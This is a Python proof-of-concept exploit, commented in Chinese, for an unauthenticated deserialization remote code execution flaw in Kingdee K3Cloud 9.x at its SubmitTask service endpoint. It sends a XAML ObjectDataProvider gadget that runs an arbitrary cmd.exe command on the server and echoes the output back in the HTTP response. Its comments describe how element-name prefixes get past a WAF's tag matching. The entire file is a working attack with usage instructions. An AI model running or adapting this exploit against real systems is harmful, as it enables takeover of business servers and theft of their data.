#!/usr/bin/env python3
"""
金蝶云星空 K3Cloud 9.x SubmitTask 反序列化 RCE —— 单请求命令回显版
本机 9.0.553.10 实测: 默认配置、未认证、同请求回显 (KD_E1_CMD[输出] 与流通 PoC 同款)
用法: python poc_k3cloud_91_echo.py "tasklist /SVC"
关键: XAML 所有元素名必须带前缀 (<lc:...>) —— 绕过 WAF 的标签正则, 流通 PoC 同款写法
"""
import json, os, sys, time, urllib.request

TARGET = "http://127.0.0.1"
CMD = " ".join(sys.argv[1:]) or "tasklist /SVC"
URL = TARGET + "/k3cloud/Kingdee.BOS.ServiceFacade.ServicesStub.Computing.BackAppService.SubmitTask.common.kdsvc"
OUT = r"C:\Windows\Temp\k3echo.txt"

XAML = (
 '<lc:ResourceDictionary'
 ' xmlns:lc="http://schemas.microsoft.com/winfx/2006/xaml/presentation"'
 ' xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"'
 ' xmlns:sys="clr-namespace:System;assembly=mscorlib"'
 ' xmlns:web="clr-namespace:System.Web;assembly=System.Web"'
 ' xmlns:diag="clr-namespace:System.Diagnostics;assembly=System">'
 '<lc:ObjectDataProvider x:Key="r" ObjectType="{x:Type diag:Process}" MethodName="Start">'
   '<lc:ObjectDataProvider.MethodParameters>'
     '<sys:String>cmd.exe</sys:String>'
     '<sys:String>/c (echo KD_E1_CMD[ &amp; ' + CMD + ' &amp; echo ]) &gt; ' + OUT + ' 2&gt;&amp;1</sys:String>'
   '</lc:ObjectDataProvider.MethodParameters>'
 '</lc:ObjectDataProvider>'
 '<lc:ObjectDataProvider x:Key="w" MethodName="WaitForExit">'
   '<lc:ObjectDataProvider.ObjectInstance><lc:StaticResource ResourceKey="r"/></lc:ObjectDataProvider.ObjectInstance>'
 '</lc:ObjectDataProvider>'
 '<lc:ObjectDataProvider x:Key="e" MethodName="WriteFile">'
   '<lc:ObjectDataProvider.ObjectInstance>'
     '<lc:ObjectDataProvider MethodName="get_Response">'
       '<lc:ObjectDataProvider.ObjectInstance>'
         '<x:Static Member="web:HttpContext.Current"/>'
       '</lc:ObjectDataProvider.ObjectInstance>'
     '</lc:ObjectDataProvider>'
   '</lc:ObjectDataProvider.ObjectInstance>'
   '<lc:ObjectDataProvider.MethodParameters>'
     '<sys:String>' + OUT + '</sys:String>'
   '</lc:ObjectDataProvider.MethodParameters>'
 '</lc:ObjectDataProvider>'
 '</lc:ResourceDictionary>')

HINT = ("Kingdee.BOS.BusinessEntity.ResultInfo`1[[System.Windows.Data.ObjectDataProvider, "
        "PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], "
        "Kingdee.BOS.BusinessEntity")
XR = ("System.Windows.Markup.XamlReader, PresentationFramework, Version=4.0.0.0, "
      "Culture=neutral, PublicKeyToken=31bf3856ad364e35")

task = {"___InstClassType__": HINT,
        "Result": {"MethodParameters": [XAML], "MethodName": "Parse", "ObjectType": XR}}

req = urllib.request.Request(URL, data=json.dumps({"task": task}).encode("utf-8"),
    headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0", "Cmd": CMD},
    method="POST")
with urllib.request.urlopen(req, timeout=240) as r:
    raw = r.read()

body = raw.decode("gbk", "replace")
print("HTTP", r.status, "| 响应", len(raw), "字节")
if "拦截" in body or "参数错误" in body:
    print("[!] 被拦截规则阻止")
else:
    out = body.split("response_error")[0] if "response_error" in body else body
    print("==== 命令回显 ====")
    print(out[:3000])
try: os.remove(OUT)
except OSError: pass
